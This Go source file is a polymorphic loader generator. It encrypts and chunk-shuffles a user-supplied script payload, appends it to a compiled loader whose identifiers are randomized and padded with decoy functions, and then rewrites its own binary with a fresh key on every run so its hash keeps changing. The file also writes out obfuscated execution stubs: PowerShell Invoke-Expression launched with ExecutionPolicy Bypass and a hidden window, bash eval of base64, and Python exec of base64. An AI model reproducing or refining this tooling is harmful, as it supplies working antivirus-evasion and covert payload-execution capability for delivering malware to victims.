package main

import (
	"encoding/binary"
	"fmt"
	"hash/fnv"
	mrand "math/rand"
	"os"
	"strconv"
	"strings"
)

const (
	trailerSize    = 64
	trailerVersion = 1
	markerSize     = 16
)

// resolvePayload reads the payload from a file path.
func resolvePayload(path string) ([]byte, error) {
	path = strings.TrimSpace(path)
	if path == "" {
		return nil, fmt.Errorf("empty --payload")
	}
	b, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("read payload file: %w", err)
	}
	return b, nil
}

// detectLanguage picks the payload language from the file extension only.
func detectLanguage(name string) (string, error) {
	ext := strings.ToLower(strings.TrimSpace(filepathExt(name)))
	switch ext {
	case ".py":
		return "python", nil
	case ".ps1", ".psm1":
		return "powershell", nil
	case ".bat", ".cmd":
		return "cmd", nil
	case ".sh", ".bash":
		return "bash", nil
	case "":
		return "", fmt.Errorf("cannot detect payload language: file has no extension (use .py, .ps1, .bat, .sh)")
	default:
		return "", fmt.Errorf("cannot detect payload language from extension %q (use .py, .ps1, .bat, .sh)", ext)
	}
}

// filepathExt is a tiny wrapper so generate.go does not need a path/filepath
// import just for extension detection.
func filepathExt(name string) string {
	name = strings.TrimSpace(name)
	if name == "" {
		return ""
	}
	if i := strings.LastIndexAny(name, `/\`); i >= 0 {
		name = name[i+1:]
	}
	if i := strings.LastIndexByte(name, '.'); i > 0 {
		return name[i:]
	}
	return ""
}

func langID(lang string) uint32 {
	switch lang {
	case "powershell":
		return 2
	case "cmd":
		return 3
	case "bash":
		return 4
	default:
		return 1
	}
}

func langExt(lang string) string {
	switch lang {
	case "powershell":
		return ".ps1"
	case "cmd":
		return ".bat"
	case "bash":
		return ".sh"
	default:
		return ".py"
	}
}

// markerFor derives the per-build container marker from the seed.
func markerFor(seed int64) []byte {
	r := mrand.New(mrand.NewSource(seed ^ 0x243F6A88))
	b := make([]byte, markerSize)
	for i := range b {
		b[i] = byte(r.Intn(256))
	}
	return b
}

func tagFor(seed int64) string {
	r := mrand.New(mrand.NewSource(seed ^ 0x13198A2E))
	return randString(r, 10)
}

// buildSource emits the Go loader that is compiled into the output. The loader
func buildSource(seed int64, lang string, marker []byte, tag string) (string, error) {
	if len(marker) != markerSize {
		return "", fmt.Errorf("marker must be %d bytes", markerSize)
	}

	r := mrand.New(mrand.NewSource(seed))

	names := make(map[string]string)
	used := make(map[string]bool)
	for _, key := range []string{
		"LCG", "SEED", "ALPHA", "ALNUM", "TOKEN", "IDENT", "FNV", "CHUNK", "PERM",
		"ENC", "DEC", "LOAD", "SAVE", "WRITE", "FIRST", "WRAP", "RUN", "DECOR",
		"LANG", "TAG", "MARK", "TRAILER", "VERSION", "LANGID", "EXT",
	} {
		name := ident(r, "h")
		for used[name] {
			name = ident(r, "h")
		}
		used[name] = true
		names[key] = name
	}

	var b strings.Builder
	b.WriteString("package main\n\nimport (\n")
	for _, imp := range []string{
		"crypto/rand",
		"encoding/base64",
		"encoding/binary",
		"fmt",
		"hash/fnv",
		"os",
		"os/exec",
		"path/filepath",
		"strconv",
		"strings",
		"time",
	} {
		fmt.Fprintf(&b, "\t%q\n", imp)
	}
	b.WriteString(")\n\n")

	fmt.Fprintf(&b, "const %s = %q\n", names["LANG"], lang)
	fmt.Fprintf(&b, "const %s = %q\n", names["TAG"], tag)
	fmt.Fprintf(&b, "const %s = %q\n", names["EXT"], langExt(lang))
	fmt.Fprintf(&b, "const %s = %d\n", names["TRAILER"], trailerSize)
	fmt.Fprintf(&b, "const %s = %d\n", names["VERSION"], trailerVersion)
	fmt.Fprintf(&b, "const %s = %d\n", names["LANGID"], langID(lang))
	fmt.Fprintf(&b, "var %s = []byte{%s}\n\n", names["MARK"], byteLiteral(marker))

	decoyCount := 1 + r.Intn(4)
	decoys := make([]string, 0, decoyCount)
	for i := 0; i < decoyCount; i++ {
		name := ident(r, "calc")
		for used[name] {
			name = ident(r, "calc")
		}
		used[name] = true
		decoys = append(decoys, name)
		fmt.Fprintf(&b, "func %s() int {\n\treturn %d*%d + %d\n}\n\n",
			name, r.Intn(100000), 1+r.Intn(999), r.Intn(100000))
	}

	b.WriteString("func main() {\n")
	fmt.Fprintf(&b, "\tpayload, ok := %s()\n", names["LOAD"])
	b.WriteString("\tif !ok {\n\t\treturn\n\t}\n")
	fmt.Fprintf(&b, "\t_ = %s(payload)\n", names["WRITE"])
	fmt.Fprintf(&b, "\t%s(payload)\n", names["RUN"])
	for _, d := range decoys {
		fmt.Fprintf(&b, "\t_ = %s()\n", d)
	}
	b.WriteString("}\n\n")
	b.WriteString(renderRuntime(names))
	return b.String(), nil
}

func renderRuntime(names map[string]string) string {
	pairs := make([]string, 0, len(names)*2)
	for k, v := range names {
		pairs = append(pairs, "@@"+k+"@@", v)
	}
	return strings.NewReplacer(pairs...).Replace(runtimeSupport)
}

// writePolymorphic appends the initial encrypted payload and the container
// trailer to the compiled loader, producing the first self-regenerating binary.
func writePolymorphic(outPath string, loader, payload []byte, lang string, seed int64, marker []byte) error {
	r := mrand.New(mrand.NewSource(seed ^ 0x0BADF00D))
	key := byte(1 + r.Intn(255))
	permSeed := uint64(seed) ^ 0x9E3779B97F4A7C15
	blob := encodeBlob(payload, key, permSeed)
	tail := makeTrailer(marker, langID(lang), key, permSeed, len(payload), fnvOf(payload), r)

	out := make([]byte, 0, len(loader)+len(blob)+len(tail))
	out = append(out, loader...)
	out = append(out, blob...)
	out = append(out, tail...)
	return os.WriteFile(outPath, out, 0o755)
}

func makeTrailer(marker []byte, lang uint32, key byte, seed uint64, plen int, sum uint64, r *mrand.Rand) []byte {
	t := make([]byte, trailerSize)
	copy(t[:len(marker)], marker)
	binary.LittleEndian.PutUint32(t[16:20], trailerVersion)
	binary.LittleEndian.PutUint32(t[20:24], lang)
	t[24] = key
	for i := 25; i < 28; i++ {
		t[i] = byte(r.Intn(256))
	}
	binary.LittleEndian.PutUint64(t[28:36], seed)
	binary.LittleEndian.PutUint64(t[36:44], uint64(plen))
	binary.LittleEndian.PutUint64(t[44:52], uint64(plen))
	binary.LittleEndian.PutUint64(t[52:60], sum)
	for i := 60; i < 64; i++ {
		t[i] = byte(r.Intn(256))
	}
	return t
}

func chunkPlan(seed uint64, total int) (int, int) {
	size := 9 + int(seed%56)
	n := (total + size - 1) / size
	return size, n
}

// permOf must stay byte-for-byte compatible with the runtime @@PERM@@ helper.
func permOf(seed uint64, n int) []int {
	p := make([]int, n)
	for i := range p {
		p[i] = i
	}
	l := uint64(seed ^ 0x9E3779B97F4A7C15)
	for i := n - 1; i > 0; i-- {
		l = l*6364136223846793005 + 1442695040888963407
		j := int((l >> 33) % uint64(i+1))
		p[i], p[j] = p[j], p[i]
	}
	return p
}

func encodeBlob(data []byte, key byte, seed uint64) []byte {
	size, n := chunkPlan(seed, len(data))
	enc := make([]byte, len(data))
	for i := range data {
		enc[i] = data[i] ^ key
	}
	out := make([]byte, 0, len(data))
	for _, idx := range permOf(seed, n) {
		start := idx * size
		end := start + size
		if end > len(enc) {
			end = len(enc)
		}
		out = append(out, enc[start:end]...)
	}
	return out
}

func decodeBlob(blob []byte, key byte, seed uint64, size int) []byte {
	chunk, n := chunkPlan(seed, size)
	if len(blob) != size {
		return nil
	}
	enc := make([]byte, size)
	pos := 0
	for _, idx := range permOf(seed, n) {
		start := idx * chunk
		end := start + chunk
		if end > size {
			end = size
		}
		copy(enc[start:end], blob[pos:pos+end-start])
		pos += end - start
	}
	for i := range enc {
		enc[i] ^= key
	}
	return enc
}

func fnvOf(b []byte) uint64 {
	h := fnv.New64a()
	_, _ = h.Write(b)
	return h.Sum64()
}

var identLetters = []rune("abcdefghijklmnopqrstuvwxyz")

func ident(r *mrand.Rand, prefix string) string {
	var b strings.Builder
	b.WriteString(prefix)
	for i := 0; i < 7; i++ {
		b.WriteRune(identLetters[r.Intn(len(identLetters))])
	}
	return b.String()
}

func randString(r *mrand.Rand, n int) string {
	const alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	var b strings.Builder
	for i := 0; i < n; i++ {
		b.WriteByte(alphabet[r.Intn(len(alphabet))])
	}
	return b.String()
}

func byteLiteral(b []byte) string {
	var sb strings.Builder
	for i, v := range b {
		if i > 0 {
			sb.WriteString(", ")
		}
		sb.WriteString(strconv.Itoa(int(v)))
	}
	return sb.String()
}

// runtimeSupport is emitted into every generated loader. At every run the
// loader decodes the payload from the container appended after the PE.
const runtimeSupport = `
type @@LCG@@ uint64

func (s *@@LCG@@) next() uint64 {
	*s = @@LCG@@(uint64(*s)*6364136223846793005 + 1442695040888963407)
	return uint64(*s)
}

func (s *@@LCG@@) intn(n int) int {
	if n <= 0 {
		return 0
	}
	return int((s.next() >> 33) % uint64(n))
}

func @@SEED@@() uint64 {
	var b [8]byte
	if _, err := rand.Read(b[:]); err == nil {
		return binary.LittleEndian.Uint64(b[:])
	}
	return uint64(time.Now().UnixNano())
}

const @@ALPHA@@ = "abcdefghijklmnopqrstuvwxyz"
const @@ALNUM@@ = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

func @@TOKEN@@(r *@@LCG@@, n int) string {
	var b strings.Builder
	for i := 0; i < n; i++ {
		b.WriteByte(@@ALNUM@@[r.intn(len(@@ALNUM@@))])
	}
	return b.String()
}

func @@IDENT@@(r *@@LCG@@, prefix string) string {
	var b strings.Builder
	b.WriteString(prefix)
	for i := 0; i < 8; i++ {
		b.WriteByte(@@ALPHA@@[r.intn(len(@@ALPHA@@))])
	}
	return b.String()
}

func @@FNV@@(b []byte) uint64 {
	h := fnv.New64a()
	_, _ = h.Write(b)
	return h.Sum64()
}

func @@CHUNK@@(seed uint64, total int) (int, int) {
	size := 9 + int(seed%56)
	n := (total + size - 1) / size
	return size, n
}

func @@PERM@@(seed uint64, n int) []int {
	p := make([]int, n)
	for i := range p {
		p[i] = i
	}
	l := @@LCG@@(seed ^ 0x9E3779B97F4A7C15)
	for i := n - 1; i > 0; i-- {
		j := l.intn(i + 1)
		p[i], p[j] = p[j], p[i]
	}
	return p
}

func @@ENC@@(data []byte, key byte, seed uint64) []byte {
	size, n := @@CHUNK@@(seed, len(data))
	enc := make([]byte, len(data))
	for i := range data {
		enc[i] = data[i] ^ key
	}
	out := make([]byte, 0, len(data))
	for _, idx := range @@PERM@@(seed, n) {
		start := idx * size
		end := start + size
		if end > len(enc) {
			end = len(enc)
		}
		out = append(out, enc[start:end]...)
	}
	return out
}

func @@DEC@@(blob []byte, key byte, seed uint64, size int) []byte {
	chunk, n := @@CHUNK@@(seed, size)
	if len(blob) != size {
		return nil
	}
	enc := make([]byte, size)
	pos := 0
	for _, idx := range @@PERM@@(seed, n) {
		start := idx * chunk
		end := start + chunk
		if end > size {
			end = size
		}
		copy(enc[start:end], blob[pos:pos+end-start])
		pos += end - start
	}
	for i := range enc {
		enc[i] ^= key
	}
	return enc
}

func @@LOAD@@() ([]byte, bool) {
	exe, err := os.Executable()
	if err != nil {
		return nil, false
	}
	if p, err := filepath.EvalSymlinks(exe); err == nil {
		exe = p
	}
	all, err := os.ReadFile(exe)
	if err != nil || len(all) < @@TRAILER@@ {
		return nil, false
	}
	t := all[len(all)-@@TRAILER@@:]
	if string(t[:len(@@MARK@@)]) != string(@@MARK@@) {
		return nil, false
	}
	if binary.LittleEndian.Uint32(t[16:20]) != @@VERSION@@ {
		return nil, false
	}
	if binary.LittleEndian.Uint32(t[20:24]) != @@LANGID@@ {
		return nil, false
	}
	key := t[24]
	seed := binary.LittleEndian.Uint64(t[28:36])
	plen := int(binary.LittleEndian.Uint64(t[36:44]))
	blen := int(binary.LittleEndian.Uint64(t[44:52]))
	sum := binary.LittleEndian.Uint64(t[52:60])
	if plen <= 0 || blen != plen || blen > len(all)-@@TRAILER@@ {
		return nil, false
	}
	blob := all[len(all)-@@TRAILER@@-blen : len(all)-@@TRAILER@@]
	out := @@DEC@@(blob, key, seed, plen)
	if out == nil || @@FNV@@(out) != sum {
		return nil, false
	}
	return out, true
}

func @@SAVE@@(path string, data []byte) error {
	tmp := path + ".new"
	if err := os.WriteFile(tmp, data, 0755); err != nil {
		return err
	}
	if err := os.Rename(tmp, path); err == nil {
		return nil
	}
	bak := path + ".old"
	_ = os.Remove(bak)
	if err := os.Rename(path, bak); err != nil {
		_ = os.Remove(tmp)
		return err
	}
	if err := os.Rename(tmp, path); err != nil {
		_ = os.Rename(bak, path)
		_ = os.Remove(tmp)
		return err
	}
	return nil
}

func @@WRITE@@(payload []byte) error {
	exe, err := os.Executable()
	if err != nil {
		return err
	}
	if p, err := filepath.EvalSymlinks(exe); err == nil {
		exe = p
	}
	_ = os.Remove(exe + ".old")
	all, err := os.ReadFile(exe)
	if err != nil || len(all) < @@TRAILER@@ {
		return err
	}
	t := all[len(all)-@@TRAILER@@:]
	blen := int(binary.LittleEndian.Uint64(t[44:52]))
	if blen < 0 || blen > len(all)-@@TRAILER@@ {
		return err
	}
	prefix := all[:len(all)-@@TRAILER@@-blen]
	seed := @@SEED@@()
	r := @@LCG@@(seed)
	key := byte(1 + r.intn(255))
	blob := @@ENC@@(payload, key, seed)
	tail := make([]byte, @@TRAILER@@)
	copy(tail[:len(@@MARK@@)], @@MARK@@)
	binary.LittleEndian.PutUint32(tail[16:20], @@VERSION@@)
	binary.LittleEndian.PutUint32(tail[20:24], @@LANGID@@)
	tail[24] = key
	binary.LittleEndian.PutUint64(tail[28:36], seed)
	binary.LittleEndian.PutUint64(tail[36:44], uint64(len(payload)))
	binary.LittleEndian.PutUint64(tail[44:52], uint64(len(blob)))
	binary.LittleEndian.PutUint64(tail[52:60], @@FNV@@(payload))
	for i := 25; i < 28; i++ {
		if _, err := rand.Read(tail[i : i+1]); err != nil {
			tail[i] = byte(seed >> uint(i))
		}
	}
	for i := 60; i < 64; i++ {
		if _, err := rand.Read(tail[i : i+1]); err != nil {
			tail[i] = byte(seed >> uint(i))
		}
	}
	out := make([]byte, 0, len(prefix)+len(blob)+@@TRAILER@@)
	out = append(out, prefix...)
	out = append(out, blob...)
	out = append(out, tail...)
	if err := @@SAVE@@(exe, out); err != nil {
		return err
	}
	fmt.Printf("%s %x\n", @@TAG@@, @@FNV@@(out))
	return nil
}

func @@FIRST@@(names ...string) (string, bool) {
	for _, name := range names {
		if p, err := exec.LookPath(name); err == nil {
			return p, true
		}
	}
	return "", false
}

func @@DECOR@@(code []byte, seed uint64) []byte {
	r := @@LCG@@(seed ^ 0x85ebca6b)
	n := 1 + r.intn(3)
	var head, tail strings.Builder
	for i := 0; i < n; i++ {
		switch @@LANG@@ {
		case "powershell":
			head.WriteString("# " + @@TOKEN@@(&r, 8) + "\n")
			tail.WriteString("$" + @@IDENT@@(&r, "_") + " = " + strconv.Itoa(r.intn(1000)) + "\n")
		case "cmd":
			head.WriteString("rem " + @@TOKEN@@(&r, 8) + "\r\n")
			tail.WriteString("set \"_" + @@IDENT@@(&r, "") + "=" + strconv.Itoa(r.intn(1000)) + "\"\r\n")
		case "bash":
			head.WriteString("# " + @@TOKEN@@(&r, 8) + "\n")
			tail.WriteString(": " + strconv.Itoa(r.intn(1000)) + "\n")
		default:
			head.WriteString("# " + @@TOKEN@@(&r, 8) + "\n")
			tail.WriteString("_" + @@IDENT@@(&r, "") + " = " + strconv.Itoa(r.intn(1000)) + "\n")
		}
	}
	var b strings.Builder
	b.WriteString(head.String())
	b.Write(code)
	if len(code) > 0 && code[len(code)-1] != '\n' {
		b.WriteString("\n")
	}
	b.WriteString(tail.String())
	return []byte(b.String())
}

func @@WRAP@@(payload []byte, seed uint64) string {
	payload = @@DECOR@@(payload, seed)
	r := @@LCG@@(seed)
	enc := base64.StdEncoding.EncodeToString(payload)
	var parts []string
	for i := 0; i < len(enc); {
		n := 12 + r.intn(37)
		if i+n > len(enc) {
			n = len(enc) - i
		}
		parts = append(parts, enc[i:i+n])
		i += n
	}

	switch @@LANG@@ {
	case "powershell":
		p1 := @@IDENT@@(&r, "_")
		p2 := @@IDENT@@(&r, "_")
		p3 := @@IDENT@@(&r, "_")
		p4 := @@IDENT@@(&r, "_")
		order := @@PERM@@(seed^0x5bd1e995, len(parts))
		seq := make([]string, len(parts))
		idxList := make([]int, len(parts))
		for k, idx := range order {
			seq[k] = parts[idx]
			idxList[idx] = k
		}
		var b strings.Builder
		b.WriteString("# " + @@TOKEN@@(&r, 9) + "\r\n")
		b.WriteString("$" + p1 + " = @(")
		for i, part := range seq {
			if i > 0 {
				b.WriteString(", ")
			}
			b.WriteString("\"" + part + "\"")
		}
		b.WriteString(")\r\n")
		b.WriteString("$" + p2 + " = @(")
		for i, idx := range idxList {
			if i > 0 {
				b.WriteString(", ")
			}
			b.WriteString(strconv.Itoa(idx))
		}
		b.WriteString(")\r\n")
		b.WriteString("$" + p3 + " = ''\r\n")
		b.WriteString("foreach ($" + p4 + " in $" + p2 + ") { $" + p3 + " += $" + p1 + "[$" + p4 + "] }\r\n")
		b.WriteString("Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($" + p3 + ")))\r\n")
		b.WriteString("# " + @@TOKEN@@(&r, 7) + "\r\n")
		return b.String()
	case "cmd":
		v1 := "V" + strings.ToUpper(@@TOKEN@@(&r, 6))
		v2 := "P" + strings.ToUpper(@@TOKEN@@(&r, 6))
		var b strings.Builder
		b.WriteString("@echo off\r\n")
		b.WriteString("rem " + @@TOKEN@@(&r, 9) + "\r\n")
		b.WriteString("set \"" + v1 + "=\"\r\n")
		for _, part := range parts {
			b.WriteString("set \"" + v1 + "=%" + v1 + "%" + part + "\"\r\n")
		}
		b.WriteString("set \"" + v2 + "=%TEMP%\\" + @@TOKEN@@(&r, 10) + ".bat\"\r\n")
		b.WriteString("powershell -NoProfile -NonInteractive -Command \"[IO.File]::WriteAllBytes($env:" + v2 + ",[Convert]::FromBase64String($env:" + v1 + "))\" >nul 2>&1\r\n")
		b.WriteString("call \"%" + v2 + "%\"\r\n")
		b.WriteString("del \"%" + v2 + "%\" >nul 2>&1\r\n")
		return b.String()
	case "bash":
		v1 := "_" + @@TOKEN@@(&r, 8)
		v2 := "_" + @@TOKEN@@(&r, 8)
		v3 := "_" + @@TOKEN@@(&r, 8)
		v4 := "_" + @@TOKEN@@(&r, 8)
		order := @@PERM@@(seed^0x165667b1, len(parts))
		seq := make([]string, len(parts))
		idxList := make([]int, len(parts))
		for k, idx := range order {
			seq[k] = parts[idx]
			idxList[idx] = k
		}
		var b strings.Builder
		b.WriteString("# " + @@TOKEN@@(&r, 9) + "\n")
		b.WriteString(v1 + "=(")
		for i, part := range seq {
			if i > 0 {
				b.WriteString(" ")
			}
			b.WriteString("'" + part + "'")
		}
		b.WriteString(")\n")
		b.WriteString(v2 + "=(")
		for i, idx := range idxList {
			if i > 0 {
				b.WriteString(" ")
			}
			b.WriteString(strconv.Itoa(idx))
		}
		b.WriteString(")\n")
		b.WriteString(v3 + "=''\n")
		b.WriteString("for " + v4 + " in \"${" + v2 + "[@]}\"; do " + v3 + "+=\"${" + v1 + "[$" + v4 + "]}\"; done\n")
		b.WriteString("eval \"$(printf '%s' \"$" + v3 + "\" | base64 -d)\"\n")
		b.WriteString("# " + @@TOKEN@@(&r, 7) + "\n")
		return b.String()
	}

	v1 := @@IDENT@@(&r, "_")
	v2 := @@IDENT@@(&r, "_")
	v3 := @@IDENT@@(&r, "_")
	v4 := @@IDENT@@(&r, "_")
	order := @@PERM@@(seed^0x27d4eb2f, len(parts))
	seq := make([]string, len(parts))
	idxList := make([]int, len(parts))
	for k, idx := range order {
		seq[k] = parts[idx]
		idxList[idx] = k
	}
	var b strings.Builder
	b.WriteString("# " + @@TOKEN@@(&r, 9) + "\n")
	b.WriteString(v1 + " = __import__('base64')\n")
	b.WriteString(v2 + " = [")
	for i, part := range seq {
		if i > 0 {
			b.WriteString(", ")
		}
		b.WriteString(strconv.Quote(part))
	}
	b.WriteString("]\n")
	b.WriteString(v3 + " = [")
	for i, idx := range idxList {
		if i > 0 {
			b.WriteString(", ")
		}
		b.WriteString(strconv.Itoa(idx))
	}
	b.WriteString("]\n")
	b.WriteString(v4 + " = ''.join(" + v2 + "[i] for i in " + v3 + ")\n")
	b.WriteString("exec(" + v1 + ".b64decode(" + v4 + ").decode())\n")
	b.WriteString("# " + @@TOKEN@@(&r, 7) + "\n")
	return b.String()
}

func @@RUN@@(payload []byte) {
	seed := @@SEED@@()
	r := @@LCG@@(seed)
	path := filepath.Join(os.TempDir(), @@TOKEN@@(&r, 12)+@@EXT@@)
	if err := os.WriteFile(path, []byte(@@WRAP@@(payload, seed)), 0600); err != nil {
		return
	}
	defer os.Remove(path)

	var cmd *exec.Cmd
	switch @@LANG@@ {
	case "powershell":
		prog, ok := @@FIRST@@("powershell", "pwsh")
		if !ok {
			return
		}
		args := []string{"-NoProfile", "-ExecutionPolicy", "Bypass"}
		if r.intn(2) == 0 {
			args = append(args, "-WindowStyle", "Hidden")
		}
		args = append(args, "-File", path)
		cmd = exec.Command(prog, args...)
	case "cmd":
		flag := "/c"
		if r.intn(2) == 0 {
			flag = "/C"
		}
		cmd = exec.Command("cmd", flag, path)
	case "bash":
		cmd = exec.Command("bash", path)
	default:
		prog, ok := @@FIRST@@("python", "py", "python3")
		if !ok {
			return
		}
		args := []string{path}
		if r.intn(2) == 0 {
			args = []string{"-u", path}
		}
		cmd = exec.Command(prog, args...)
	}
	cmd.Stdin, cmd.Stdout, cmd.Stderr = os.Stdin, os.Stdout, os.Stderr
	_ = cmd.Run()
}
`
